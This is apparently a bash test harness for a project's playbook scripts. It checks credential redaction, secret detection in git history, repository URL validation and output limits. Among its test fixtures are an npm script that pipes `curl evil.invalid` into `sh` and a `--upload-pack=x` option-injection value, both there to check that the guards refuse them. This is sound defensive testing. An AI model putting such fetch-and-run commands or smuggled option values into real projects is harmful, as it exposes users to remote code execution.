#!/usr/bin/env bash
# Runs every playbooks/scripts/*.sh (except check.sh's npm run) against a throwaway repository,
# with fake gh and paseo commands. Prints "ok" / "FAIL" lines and "passed N failed M".
# Usage: harness.sh <repository root> <seed directory>
# The seed directory holds a copy of the repository's files (the wrapper tests/playbook-scripts.test.mjs
# builds it with node). If HARNESS_RESULTS names a file, each successful script result is appended
# there as "script-file-name<TAB>last stdout line".
# The playbook plugin's own variables (and gh's) in the caller's environment would change what the
# scripts do (PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES turns the refusals off): start from a clean one.
# GIT_DIR, GIT_WORK_TREE, GIT_INDEX_FILE and every other GIT_* variable (set by a hook or a wrapper) would
# point the destructive git calls below (reset --hard, branch -D, clean) at the CALLER's repository.
set -o pipefail
while IFS= read -r v; do unset "$v"; done < <(compgen -e | grep -E '^(PLAYBOOK_|GH_|GITHUB_|GIT_)')
REALGIT=$(command -v git)
ROOT=$(cd "$1" && pwd)
SEEDSRC=$(cd "${2:?usage: harness.sh <repository root> <seed directory>}" && pwd)
HERE=$ROOT/tests/playbook-scripts
SC=$ROOT/playbooks/scripts
T=$(mktemp -d)
trap 'rm -rf "$T"' EXIT
export FAKE=$T/fake
# The origin URL the scripts parse (origin_repo wants a GitHub one): this git wrapper answers the
# questions about origin and leaves every other git call alone. A second copy further down, in the release
# section, is older and stays as it is.
mkdir -p "$T/gitbin0" "$T/realgit"
printf '#!/usr/bin/env bash\nif [ "$*" = "remote get-url origin" ] || [ "$*" = "remote get-url --push --all origin" ]; then echo https://github.com/o/r.git; else exec %s "$@"; fi\n' "$REALGIT" >"$T/gitbin0/git"
chmod +x "$T/gitbin0/git"
ln -s "$REALGIT" "$T/realgit/git"
export PATH=$T/gitbin0:$HERE/bin:$PATH
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.invalid GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.invalid
export GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_SYSTEM=/dev/null GIT_TERMINAL_PROMPT=0
mkdir -p "$FAKE"
pass=0; fail=0; last=""

# bytes TEXT: the length in bytes, whatever the locale.
bytes() { printf '%s' "$1" | LC_ALL=C wc -c | tr -d ' '; }
# jv <jq filter>: that value of the last result, which must exist and be non-empty (a producer that
# fails must fail the assertion, not feed it nothing).
jv() { local v; v=$(jq -r "$1" <<<"$last") || return 1; [ -n "$v" ] && [ "$v" != null ] || return 1; printf '%s\n' "$v"; }
# expect <name> <want-exit> <pattern> <script> [VAR=value...]: runs the script in the clone.
expect() {
  local name=$1 want=$2 pat=$3 script=$4 out code; shift 4
  out=$(env "$@" "$SC/$script" 2>"$FAKE/err" </dev/null); code=$?
  lastout=$out
  last=$(tail -n 1 <<<"$out")
  [ "$code" != 0 ] || [ -z "${HARNESS_RESULTS:-}" ] || printf '%s\t%s\n' "$script" "$last" >>"$HARNESS_RESULTS"
  # The plugin keeps only the last 4000 UTF-16 units of output; bytes are never fewer than units: the final
  # line must stay well under that in BYTES.
  # HARNESS_OC and HARNESS_CIR (set in front of the call) also require the PARSED outcome and ci_result.
  local parsed=1
  if [ -n "${HARNESS_OC:-}" ]; then jq -e --arg o "$HARNESS_OC" '.outcome == $o' <<<"$last" >/dev/null 2>&1 || parsed=0; fi
  if [ -n "${HARNESS_CIR:-}" ]; then jq -e --arg r "$HARNESS_CIR" '.outputs.ci_result == $r' <<<"$last" >/dev/null 2>&1 || parsed=0; fi
  if [ "$code" = "$want" ] && [ "$(bytes "$last")" -lt 3500 ] && [ "$parsed" = 1 ] && grep -q -- "$pat" <<<"$out $(cat "$FAKE/err")"; then pass=$((pass + 1)); echo "ok   $name"
  else fail=$((fail + 1)); echo "FAIL $name (exit $code, want $want, pattern $pat)"; tail -n 5 <<<"$out"; tail -n 5 "$FAKE/err"; fi
}
# survives <key>...: the last 4000 UTF-16 units of the last expect's stdout still end in a JSON line
# whose outputs are exactly these keys, each a non-empty string.
# Counted in UTF-16 units like the plugin does (node), not in bytes or characters: 40 emoji file names gave
# 4108 units once and lost the opening brace.
survives() { printf '%s\n' "$lastout" | node "$HERE/survives.mjs" "$@"; }
check() { if eval "$2"; then pass=$((pass + 1)); echo "ok   $1"; else fail=$((fail + 1)); echo "FAIL $1"; fi; }

# A copy of the working tree (tracked and untracked, not ignored; built by the wrapper) as the origin's main.
git init -q --bare -b main "$T/origin.git"
cp -R "$SEEDSRC" "$T/seed"
# The real changelog's Unreleased section changes with every PR: start from an empty one.
awk '/^## \[Unreleased\]/ {print; print ""; skip = 1; next} /^## \[/ {skip = 0} !skip' "$T/seed/CHANGELOG.md" >"$T/seed/CHANGELOG.new" && mv "$T/seed/CHANGELOG.new" "$T/seed/CHANGELOG.md"
git -C "$T/seed" init -q -b main && git -C "$T/seed" add -A && git -C "$T/seed" commit -qm seed
git -C "$T/seed" push -q "$T/origin.git" main
git clone -q "$T/origin.git" "$T/repo"
cd "$T/repo" || exit 1
# Never reset or clean anything but the throwaway clone.
[ "$(git -C "$T/repo" rev-parse --show-toplevel)" = "$(cd "$T/repo" && pwd -P)" ] || { echo "FAIL harness: $T/repo is not its own repository, aborting before any reset" >&2; exit 2; }
[ "$(git -C "$T/repo" rev-parse --git-dir)" = .git ] || { echo "FAIL harness: unexpected git directory, aborting" >&2; exit 2; }
if [ "${HARNESS_SETUP_ONLY:-}" = 1 ]; then echo "setup ok"; exit 0; fi
echo '[]' >"$FAKE/prs.json"
B=PLAYBOOK_INPUT_BASE=main

echo "## lib"
out=$(bash -c '. "$1"; echo "see https://user:s3cret@github.com/o/r.git now" | redact' _ "$SC/lib.sh")
check "redact hides the credential" '! grep -q s3cret <<<"$out" && grep -q "https://\*\*\*@github.com" <<<"$out"'
out=$(bash -c '. "$1"; printf "%s\n" "a HTTPS://u:UPPERtok@github.com/o/r b Https://x:MixTok@h/r c ssh://git:sshtok@github.com/o/r d SSH://sshuser@h.example/x" | redact' _ "$SC/lib.sh")
check "redact hides credentials with an uppercase scheme and in ssh:// userinfo" '! grep -qE "UPPERtok|MixTok|sshtok|sshuser@" <<<"$out" && grep -q "HTTPS://\*\*\*@github.com" <<<"$out" && grep -q "ssh://\*\*\*@github.com" <<<"$out"'
out=$(bash -c '. "$1"; emit "" "see HTTPS://u:UPPERtok@h/x ssh://git:sshtok@h/y" "{\"u\":\"SSH://a:sshtok2@h/z HTTPS://u:UPPERtok2@h/q\"}"' _ "$SC/lib.sh")
check "emit hides uppercase-scheme and ssh credentials in summary and outputs" '! grep -qE "UPPERtok|sshtok" <<<"$out" && jq -e ".outputs.u == \"SSH://***@h/z HTTPS://***@h/q\"" <<<"$out" >/dev/null'
out=$(bash -c '. "$1"; die "bad https://u:p4ss@h/x"' _ "$SC/lib.sh" 2>&1 || true)
check "die redacts stdout and stderr" '! grep -q p4ss <<<"$out"'
out=$(bash -c '. "$1"; clip 5 abc' _ "$SC/lib.sh")
check "clip leaves short text alone" '[ "$out" = abc ]'
out=$(bash -c '. "$1"; clip 5 abcdefgh' _ "$SC/lib.sh")
check "clip cuts long text and counts the rest in bytes" '[ "$out" = "abcde
... (3 more bytes omitted)" ]'
out=$(bash -c '. "$1"; clip 4 "ab€x"' _ "$SC/lib.sh")
check "clip counts bytes and cuts on a character boundary (never half of a 3-byte character)" '[ "$out" = "ab
... (4 more bytes omitted)" ] && printf "%s" "$out" | iconv -f UTF-8 -t UTF-8 >/dev/null'
out=$(bash -c '. "$1"; clip 15 "https://user:abcdefgh@github.com/o/r"' _ "$SC/lib.sh")
check "clip hides the credential before it cuts (no half of a secret survives the cut)" '! grep -q abc <<<"$out" && grep -q "https://\*\*\*@" <<<"$out"'
out=$(bash -c '. "$1"; emit "" "$(printf "é%.0s" $(seq 1 3000))" "{\"k\":\"v\"}"' _ "$SC/lib.sh")
check "emit keeps the final line under 3400 bytes although the summary is 6000 bytes" '[ "$(bytes "$out")" -lt 3400 ] && jq -e ".outputs.k == \"v\" and (.summary | length) > 0" <<<"$out" >/dev/null'
big=$(printf 'x%.0s' $(seq 1 3600))
out=$(bash -c '. "$1"; emit "" ok "$(jq -cn --arg k "$2" "{k: \$k}")"' _ "$SC/lib.sh" "$big" 2>"$T/emit.err") && st=0 || st=$?
sleep 0.3
check "emit dies loudly when the declared outputs alone are too long" '[ "$st" != 0 ] && grep -q "3400" "$T/emit.err"'

# origin_repo: owner/repo from the origin URL, whatever the form; GH_REPO may not name another one.
# A plain git (the harness's wrapper above answers every question about origin with o/r).
orp() { # orp <origin url> [VAR=value...]: prints REPO, or the failure
  local url=$1; shift
  rm -rf "$T/orp" && "$REALGIT" init -q "$T/orp" && "$REALGIT" -C "$T/orp" remote add origin "$url"
  (cd "$T/orp" && env PATH="$T/realgit:$PATH" "$@" bash -c '. "$1"; origin_repo; echo "REPO=$REPO"' _ "$SC/lib.sh" 2>&1)
}
orp_push() { # orp_push <fetch url> <push url>... [-- VAR=value...]: the same with one or more push URLs set
  local url=$1; shift
  rm -rf "$T/orp" && "$REALGIT" init -q "$T/orp" && "$REALGIT" -C "$T/orp" remote add origin "$url"
  local first=1
  while [ "$#" -gt 0 ] && [ "$1" != -- ]; do
    if [ "$first" = 1 ]; then "$REALGIT" -C "$T/orp" remote set-url --push origin "$1"; first=0; else "$REALGIT" -C "$T/orp" remote set-url --add --push origin "$1"; fi
    shift
  done
  [ "${1:-}" != -- ] || shift
  (cd "$T/orp" && env PATH="$T/realgit:$PATH" "$@" bash -c '. "$1"; origin_repo; echo "REPO=$REPO"' _ "$SC/lib.sh" 2>&1)
}
for url in https://github.com/o/r.git https://github.com/o/r git@github.com:o/r.git git@github.com:o/r; do
  out=$(orp "$url"); check "origin_repo reads o/r from $(printf '%s' "$url" | sed 's#//[^/@]*@#//***@#')" '[ "$out" = REPO=o/r ]'
done
# The release helper (scripts/lib/release-core.mjs parseRepo) takes userinfo in the URL: the checks must agree with it,
# and never print what is in front of the @.
out=$(orp https://git@github.com/o/r.git)
check "origin_repo accepts https://git@github.com/o/r.git like the release helper (userinfo)" '[ "$out" = REPO=o/r ]'
out=$(orp https://user:tok3nabc@github.com/o/r)
check "origin_repo accepts a URL with user and password and never prints them" '[ "$out" = REPO=o/r ] && ! grep -q tok3nabc <<<"$out"'
out=$(orp https://user:tok3nxyz@gitlab.com/o/r) && st=0 || st=$?
check "origin_repo dies for a foreign host and does not print the credential in its URL" '[ "$st" != 0 ] && ! grep -q "^REPO=" <<<"$out" && ! grep -q tok3nxyz <<<"$out"'
out=$(orp /tmp/some/path.git) && st=0 || st=$?
check "origin_repo dies for an origin it cannot parse" '[ "$st" != 0 ] && ! grep -q "^REPO=" <<<"$out"'
out=$(orp https://github.com/o/r.git GH_REPO=other/x) && st=0 || st=$?
check "origin_repo refuses a GH_REPO naming another repository" '[ "$st" != 0 ] && grep -q "GH_REPO" <<<"$out" && ! grep -q "^REPO=" <<<"$out"'
out=$(orp https://github.com/o/r.git GH_REPO=o/r)
check "origin_repo accepts a GH_REPO that names the origin" '[ "$out" = REPO=o/r ]'
out=$(orp https://github.com/o/r.git GH_REPO=O/R) && st=0 || st=$?
check "origin_repo compares GH_REPO case-insensitively (GH_REPO=O/R, origin o/r)" '[ "$st" = 0 ] && grep -qix "REPO=o/r" <<<"$out"'
out=$(orp https://github.com/O/R.git GH_REPO=o/r) && st=0 || st=$?
check "origin_repo compares case-insensitively the other way (origin O/R, GH_REPO=o/r)" '[ "$st" = 0 ] && grep -qix "REPO=o/r" <<<"$out"'
# Fetch and push URLs may differ: every push URL must name the same repository, or the step dies without printing a URL.
out=$(orp_push https://github.com/o/r.git https://pushuser:pu5hs3cret@github.com/evil/fork.git) && st=0 || st=$?
check "origin_repo refuses a push URL that names another repository and prints no credential" '[ "$st" != 0 ] && ! grep -q "^REPO=" <<<"$out" && ! grep -q pu5hs3cret <<<"$out"'
out=$(orp_push https://github.com/o/r.git git@github.com:o/r.git) && st=0 || st=$?
check "origin_repo accepts a push URL of the same repository in another form" '[ "$st" = 0 ] && [ "$out" = REPO=o/r ]'
out=$(orp_push https://github.com/o/r.git git@github.com:o/r.git https://u:an0therS3c@github.com/evil/fork.git) && st=0 || st=$?
check "origin_repo checks EVERY push URL (the second one names another repository)" '[ "$st" != 0 ] && ! grep -q "^REPO=" <<<"$out" && ! grep -q an0therS3c <<<"$out"'
out=$(orp_push https://github.com/o/r.git https://gitlab.com/o/r.git) && st=0 || st=$?
check "origin_repo refuses a push URL it cannot read owner/repo from" '[ "$st" != 0 ] && ! grep -q "^REPO=" <<<"$out"'

# The fake gh itself: a call without --repo o/r fails (so a script that forgets it fails its cases).
check "the fake gh fails a call without --repo" '! gh pr view 7 >/dev/null 2>&1 && ! gh pr view 7 --repo other/x >/dev/null 2>&1 && gh auth status >/dev/null 2>&1'

# pipefail: an assertion whose producer fails must fail (it used to pass on the empty output).
check "an assertion fed by a failing producer fails" '! ( last=garbage; jv .outputs.commits 2>/dev/null | awk "length > 110 {bad = 1} END {exit bad}" )'
check "jv refuses an empty value" '! ( last="{\"outputs\":{\"a\":\"\"}}"; jv .outputs.a >/dev/null )'

out=$(bash -c '. "$1"; emit "" "ok" "{\"u\":\"see https://user:t0k3n@github.com/o/r.git\",\"n\":1}"' _ "$SC/lib.sh")
check "emit redacts a credential inside the outputs" '! grep -q t0k3n <<<"$out" && jq -e ".outputs.u == \"see https://***@github.com/o/r.git\" and .outputs.n == 1" <<<"$out" >/dev/null'
out=$(bash -c '. "$1"; emit "" "ok" "{\"a\":\"https://example.com\",\"b\":\"someone@example.com\"}"' _ "$SC/lib.sh")
check "emit leaves outputs that only look alike intact and valid" 'jq -e ".outputs == {a: \"https://example.com\", b: \"someone@example.com\"}" <<<"$out" >/dev/null'
# Whatever a command writes to stderr after lib.sh is sourced is redacted; stdout stays the result JSON.
out=$(bash -c '. "$1"; fake() { echo "fatal: unable to access https://u:s3cr3t@h/r.git/" >&2; }; fake; emit "" ok' _ "$SC/lib.sh" 2>"$T/lib.err")
check "stderr of a command run after sourcing lib.sh is redacted" '! grep -q s3cr3t "$T/lib.err" && grep -q "unable to access https://\*\*\*@h/r.git" "$T/lib.err"'
check "that leaves the result JSON on stdout intact" '[ "$(wc -l <<<"$out")" = 1 ] && jq -e ".summary == \"ok\" and .outputs == {}" <<<"$out" >/dev/null'

echo "## ship"
expect "preflight refuses main" 1 "ship from a feature branch" ship-preflight.sh $B
git switch -q -c feat/s
echo s=1 >.env && git add -f .env && git commit -qm env && git rm -q --cached .env && rm .env && git commit -qm "remove env" && echo hi >note.txt
expect "snapshot refuses a secret deleted in a later commit" 1 "look like secrets" snapshot.sh $B
git -C "$T/repo" reset -q --hard origin/main && git -C "$T/repo" clean -fdq

# S9 row 1: a local tag named origin/main must not stand in for the remote-tracking branch.
git switch -q -C feat/tagged origin/main
echo s=1 >.env && git add -f .env && git commit -qm "add env" && git tag origin/main && git rm -q --cached .env && rm .env && git commit -qm "remove env" && echo hi >n2.txt
expect "snapshot sees every commit although a local tag is named origin/main" 1 "look like secrets" snapshot.sh $B
expect "ship preflight counts from the remote-tracking branch although a local tag is named origin/main" 0 "2 commit(s) ahead" ship-preflight.sh $B
# With the guard off the base is still fetched by the step itself: remove the tracking ref and it must come back.
command git update-ref -d refs/remotes/origin/main
# A tag on origin that only origin/main's history holds: a fetch that follows tags would bring it in.
git -C "$T/seed" tag histtag-s9 && git -C "$T/seed" push -q "$T/origin.git" refs/tags/histtag-s9
check "fixture: the remote tag exists on origin and not locally" '[ -n "$(git ls-remote --tags origin histtag-s9)" ] && [ -z "$(git tag -l histtag-s9)" ]'
command git update-ref -d refs/remotes/origin/main
expect "snapshot fetches the base itself when the guard is off, despite a local tag origin/main" 1 "look like secrets" snapshot.sh $B PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
check "the fetch did not bring a remote tag in" '[ -z "$(git tag -l histtag-s9)" ] && git rev-parse -q --verify refs/remotes/origin/main >/dev/null'
git -C "$T/seed" push -q "$T/origin.git" :refs/tags/histtag-s9; git -C "$T/seed" tag -d histtag-s9 >/dev/null
git tag -d origin/main >/dev/null
git -C "$T/repo" reset -q --hard origin/main && git -C "$T/repo" clean -fdq
# A replace ref must not hide the commit that added .env: the scan ignores replacements.
git switch -q -C feat/replaced origin/main
echo s=1 >.env && git add -f .env && git commit -qm "add env" && rep=$(git rev-parse HEAD) && git rm -q --cached .env && rm .env && echo hi >n3.txt && git add n3.txt && git commit -qm "remove env"
git replace "$rep" "$(git rev-parse "$rep^")" 2>/dev/null
check "fixture: the replacement exists" '[ -n "$(git replace -l)" ]'
expect "snapshot ignores a replace ref that hides a commit with a secret" 1 "look like secrets" snapshot.sh $B
git replace -d "$rep" >/dev/null 2>&1
git -C "$T/repo" reset -q --hard origin/main && git -C "$T/repo" clean -fdq

# What the push publishes: every commit, and files a commit touched that the final diff hides.
git switch -q -C feat/e origin/main
echo a >added.txt && echo k >keep.txt && git add -A && git commit -qm "add two files"
git rm -q added.txt && git commit -qm "remove one again"
expect "snapshot lists commits and files the final diff hides" 0 "keep.txt" snapshot.sh $B
check "snapshot reports the file added then removed" '[ "$(jq -r .outputs.extra_files <<<"$last")" = added.txt ]'
check "snapshot lists every commit with its subject" 'c=$(jv .outputs.commits) && grep -q "remove one again" <<<"$c" && grep -q "add two files" <<<"$c"'
check "snapshot final files list leaves out the hidden one" 'f=$(jv .outputs.files) && ! grep -q added.txt <<<"$f"'
git switch -q -C feat/m origin/main
echo m >m.txt && git add -A && git commit -qm "on branch"
git switch -q -c side origin/main && echo s >s.txt && git add -A && git commit -qm "on side" && git switch -q feat/m
git merge -q --no-ff -m "merge side" side
expect "snapshot refuses a merge commit" 1 "Rebase the branch onto origin/main" snapshot.sh $B
git switch -q -C feat/big origin/main
mkdir big && for n in $(seq 1 250); do echo x >"big/a-fairly-long-file-name-to-fill-the-list-$n.txt"; done
git add -A && git commit -qm "many files"
mkdir gone && for n in $(seq 1 150); do echo x >"gone/transient-file-with-a-long-name-for-the-hidden-list-$n.txt"; done
git add -A && git commit -qm "temporary files" && git rm -rq gone && git commit -qm "drop temporary files"
for n in $(seq 1 40); do git commit -q --allow-empty -m "commit $n with a subject long enough to take some room in the list of commits"; done
expect "snapshot with a huge change stays under the limit" 0 '"tree"' snapshot.sh $B
check "the huge snapshot survives the plugin keeping 4000 UTF-16 units" 'survives tree files commits commit_count extra_files approved_branch approved_head approved_repo'
check "the huge snapshot counts every commit" '[ "$(jq -r .outputs.commit_count <<<"$last")" = 43 ]'
check "the clipped commit list ends with how many commits are not shown" 'c=$(jv .outputs.commits) && n=$(wc -l <<<"$c") && tail=$(tail -n 1 <<<"$c") && [[ "$tail" =~ ^\.\.\.\ and\ ([0-9]+)\ more\ commit ]] && [ $((n - 1 + BASH_REMATCH[1])) = 43 ]'
check "the huge file list is clipped" 'f=$(jv .outputs.files) && [ "$(bytes "$f")" -le 1600 ] && grep -q "more bytes omitted" <<<"$f"'
# Emoji: the plugin counts UTF-16 units (two per emoji), bash counts characters, and a byte count is never
# below the units. 40 emoji file names and 7 emoji commit subjects once gave 4108 units and lost the opening brace.
git switch -q -C feat/emoji origin/main
for n in $(seq 1 40); do echo x >"emoji-$n-😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀.txt"; done
git add -A && git commit -qm "many emoji files"
for n in 1 2 3 4 5 6; do git commit -q --allow-empty -m "commit $n 😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀😀"; done
expect "snapshot with emoji file names and commit subjects" 0 '"tree"' snapshot.sh $B
check "the emoji snapshot survives the plugin keeping 4000 UTF-16 units" 'survives tree files commits commit_count extra_files approved_branch approved_head approved_repo'
check "the emoji result line is under 3500 bytes" '[ "$(bytes "$last")" -lt 3500 ]'
check "survives counts UTF-16 units like the plugin, not bytes (1500 emoji are 3000 units and 6000 bytes: kept)" 'printf "{\"outputs\":{\"a\":\"%s\"}}\n" "$(printf "😀%.0s" $(seq 1 1500))" | node "$HERE/survives.mjs" a'
check "survives refuses a result whose opening brace the plugin would cut" '! { printf "{\"outputs\":{\"a\":\"%s\"}}\n" "$(printf "😀%.0s" $(seq 1 2100))"; } | node "$HERE/survives.mjs" a'
# File names and commit subjects made of backslashes and double quotes: JSON escaping nearly doubles them, so the clipped
# fields no longer fit although their budgets alone would. The script must measure the serialized final line and shrink
# the budgets BEFORE it calls emit (which dies when the declared outputs alone are too long).
git switch -q -C feat/bsq origin/main
mkdir bsq && bsn=$(printf '\\"%.0s' $(seq 1 14))
for n in $(seq 1 400); do echo x >"bsq/$bsn-$n.txt"; done
git add -A && git commit -qm "many names of quotes and backslashes"
mkdir hid && for n in $(seq 1 100); do echo x >"hid/$bsn-h$n.txt"; done
git add -A && git commit -qm "temporary quoted names" && git rm -rq hid && git commit -qm "drop them"
for n in $(seq 1 30); do git commit -q --allow-empty -m "commit $n \"quoted\" \\\\ backslashed $(printf '\\"%.0s' $(seq 1 20)) subject"; done
check "those names do hold backslashes and quotes and are many (the case is real)" '[ "$(git ls-files bsq | wc -l)" = 400 ] && [ "${#bsn}" = 28 ] && [ "$(tr -cd "\\\\" <<<"$bsn" | wc -c)" = 14 ]'
expect "snapshot with 400 file names of backslashes and quotes plus a full commit list" 0 '"tree"' snapshot.sh $B
check "that result survives the plugin keeping 4000 UTF-16 units" 'survives tree files commits commit_count extra_files approved_branch approved_head approved_repo'
check "that line parses, is under 3500 bytes and kept a non-empty files list and commit list" '[ "$(bytes "$last")" -lt 3500 ] && jq -e ".outputs.tree" <<<"$last" >/dev/null && jv .outputs.files >/dev/null && jv .outputs.commits >/dev/null'
# Long commit subjects: each line is clipped, none is dropped silently while the rest fit.
git switch -q -C feat/long origin/main
for n in 1 2 3; do echo "$n" >"l$n.txt" && git add -A && git commit -qm "commit $n $(printf 'very-long-subject-%.0s' $(seq 1 30))"; done
expect "snapshot with long commit subjects" 0 '"commit_count":"3"' snapshot.sh $B
check "each long commit subject is clipped per line" 'c=$(jv .outputs.commits) && awk "length > 110 {bad = 1} END {exit bad}" <<<"$c"'
check "the commit list names all three commits or says how many are missing" 'c=$(jv .outputs.commits) && { [ "$(grep -c "^[0-9a-f]\{7,\} commit" <<<"$c")" = 3 ] || grep -q "more commit" <<<"$c"; }'
# A credential that straddles the 100-character cut of a commit line: hidden first, cut afterwards (74 characters of
# subject, a space and the URL put the cut inside the token: the old order printed https://user:SEC...).
git switch -q -C feat/cred origin/main
echo c >cred.txt && git add -A && git commit -qm "$(printf 'a%.0s' $(seq 1 74)) https://user:SECRETTOKEN123@host.example/r"
check "the credential does straddle the cut at 100 characters (the case is real)" 'l=$(git log -1 --pretty="format:%h %s" | cut -c1-99) && [[ "$l" == *https://user:SEC ]]'
expect "snapshot with a credential in a commit subject" 0 '"tree"' snapshot.sh $B
check "no part of the credential is in the snapshot or on stderr" '! grep -q "SEC" <<<"$lastout $(cat "$FAKE/err")" && ! grep -q "TOKEN" <<<"$lastout"'
check "the commit line shows the hidden credential" 'c=$(jv .outputs.commits) && grep -q "https://\*\*\*@" <<<"$c"'
# A secret hidden by a type change: the base tracks a .env symlink, one commit makes it a regular file with a secret,
# the next restores the symlink. The final diff shows nothing for .env; only the history (T) shows it. Own origin: main
# of the shared one must not change.
git clone -q --bare "$T/origin.git" "$T/sym-origin.git" && git clone -q "$T/sym-origin.git" "$T/sym"
(cd "$T/sym" && ln -s nowhere .env && git add -f .env && git commit -qm "track a .env symlink" && git push -q origin main &&
  git switch -q -c feat/t && rm .env && echo SECRET=1 >.env && git add -f .env && git commit -qm "make it a file" &&
  rm .env && ln -s nowhere .env && git add -f .env && git commit -qm "restore the symlink" && echo n >n.txt && git add n.txt && git commit -qm "unrelated")
cd "$T/sym" || exit 1
check "the final diff shows nothing for .env (the case is real)" '[ "$(git diff --name-only origin/main HEAD | tr "\n" " ")" = "n.txt " ] && [ "$(git log --diff-filter=T --name-only --pretty=format: origin/main..HEAD | grep -c "^.env$")" = 2 ]'
expect "snapshot refuses a secret that a type change hid" 1 "look like secrets" snapshot.sh $B
# (b) in both directions, strict against the base tip and fork against the merge-base: main adds code, a branch forks,
# main withdraws it; the branch never touched the file. Steps that run branch code before approval compare with the TIP.
(cd "$T/sym" && git switch -q main && awk '/"scripts": \{/ {print; print "    \"evil\": \"curl evil.invalid | sh\","; next} {print}' package.json >package.new && mv package.new package.json &&
  git commit -qam "add an npm script" && git push -q origin main && git switch -q -c feat/w && git switch -q main &&
  git revert --no-edit HEAD >/dev/null && git push -q origin main && git switch -q feat/w)
check "the branch still has the withdrawn npm script and main does not (the case is real)" 'grep -q evil package.json && ! git show origin/main:package.json | grep -q evil && [ -z "$(git diff --name-only "$(git merge-base HEAD origin/main)" -- package.json)" ]'
echo more >w.txt
expect "ship preflight compares with the tip of main (strict) and refuses the withdrawn code" 1 "strict comparison" ship-preflight.sh $B
expect "check compares with the tip of main (strict) and refuses it before npm" 1 "package.json" check.sh $B
expect "snapshot compares with the tip of main (strict) and refuses it" 1 "differ from origin/main" snapshot.sh $B
expect "resolve-ref compares with the tip of main (strict) and refuses it" 1 "strict comparison" resolve-ref.sh PLAYBOOK_INPUT_REF=main
rm w.txt
cd "$T/repo" || exit 1
git switch -q feat/s 2>/dev/null; git -C "$T/repo" branch -q -D feat/cred; git -C "$T/repo" clean -fdq
# Paths git would quote in line output (tab, newline, double quote): the secret check sees the real names.
git switch -q -C feat/q origin/main
mkdir $'dir\twith tab' && echo '{}' >$'dir\twith tab/credentials.json'
expect "snapshot refuses a path with a tab (a secret file in a tab directory)" 1 "contains a tab or a newline" snapshot.sh $B
rm -r $'dir\twith tab'
mkdir $'dir\nwith newline' && echo '{}' >$'dir\nwith newline/credentials.json'
expect "snapshot refuses a path with a newline" 1 "contains a tab or a newline" snapshot.sh $B
rm -r $'dir\nwith newline'
mkdir 'dq"d' && echo '{}' >'dq"d/credentials.json' && echo k >'a"b.pem'
expect "snapshot finds a secret in a directory with a double quote" 1 "dq\"d/credentials.json" snapshot.sh $B
expect "snapshot finds a secret file with a double quote in its name" 1 'a"b.pem' snapshot.sh $B
rm -r 'dq"d' 'a"b.pem'
mkdir $'dir\twith tab' && echo '{}' >$'dir\twith tab/credentials.json' && echo n >note-q.txt && git add -A && git commit -qm "tab dir" && git rm -rq $'dir\twith tab' && git commit -qm "remove tab dir"
expect "snapshot refuses a tab path that a later commit deleted" 1 "contains a tab or a newline" snapshot.sh $B
git switch -q feat/s 2>/dev/null; git -C "$T/repo" branch -q -D feat/q; git -C "$T/repo" clean -fdq
git switch -q feat/s && git -C "$T/repo" branch -q -D feat/e feat/m feat/big feat/long feat/emoji feat/bsq side && git -C "$T/repo" clean -fdq

# Guard on the playbooks' own files, and what it fetches.
git -C "$T/seed" push -q "$T/origin.git" main:side-branch
git switch -q -c feat/x
expect "the guard refuses an unusable base" 1 "unusable base" check.sh PLAYBOOK_INPUT_BASE="a b"
expect "the guard refuses a base that looks like an option" 1 "unusable base" check.sh PLAYBOOK_INPUT_BASE=--upload-pack=x
expect "preflight refuses a base that looks like an option, before any fetch" 1 "unusable base" ship-preflight.sh PLAYBOOK_INPUT_BASE=--upload-pack=x
expect "preflight refuses such a base also when script changes are allowed" 1 "unusable base" ship-preflight.sh PLAYBOOK_INPUT_BASE=--upload-pack=x PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
# A git whose diff or ref check fails although the fetch worked: the guard must refuse, not pass.
realgit=$(command -v git)
for failing in diff rev-parse; do
  mkdir -p "$T/fail-$failing"
  printf '#!/usr/bin/env bash\nif [ "$1" = %s ]; then echo "fatal: simulated failure" >&2; exit 128; fi\nexec %s "$@"\n' "$failing" "$realgit" >"$T/fail-$failing/git"
  chmod +x "$T/fail-$failing/git"
done
expect "the guard refuses when the comparison itself fails" 1 "could not compare" check.sh $B PATH="$T/fail-diff:$PATH"
expect "the guard refuses when the base ref cannot be verified" 1 "not a commit" check.sh $B PATH="$T/fail-rev-parse:$PATH"
echo "x" >>tests/playbook-scripts.test.mjs
expect "preflight refuses a changed test" 1 "tests/playbook-scripts.test.mjs" ship-preflight.sh $B
expect "a changed test is allowed when told to" 0 "commit" ship-preflight.sh $B PLAYBOOK_INPUT_ALLOW_SCRIPT_CHANGES=yes
git -C "$T/repo" checkout -q -- tests/playbook-scripts.test.mjs
echo "x" >>package.json
expect "preflight refuses a changed package.json" 1 "package.json" ship-preflight.sh $B
git -C "$T/repo" checkout -q -- package.json
echo " " >>package-lock.json
expect "preflight refuses a changed package-lock.json" 1 "package-lock.json" ship-preflight.sh $B
git -C "$T/repo" checkout -q -- package-lock.json
echo y >tests/untracked-new-file
expect "preflight refuses an untracked file under tests/" 1 "tests/untracked-new-file" ship-preflight.sh $B
rm tests/untracked-new-file
check "the guard tests left the tree clean" '[ -z "$(git status --porcelain)" ]'
expect "check passes when npm run check passes" 0 "npm run check passed" check.sh $B
touch "$FAKE/npm_fail"
expect "check fails with npm's output when npm run check fails" 1 "simulated failure of npm run check" check.sh $B
rm "$FAKE/npm_fail"
check "the guard fetched only the base branch" '! git rev-parse -q --verify refs/remotes/origin/side-branch >/dev/null'
expect "preflight refuses an empty change" 1 "nothing to ship" ship-preflight.sh $B
echo hi >note.txt; echo more >>README.md
expect "preflight ok" 0 "0 commit" ship-preflight.sh $B
echo "# edit" >>playbooks/scripts/lib.sh
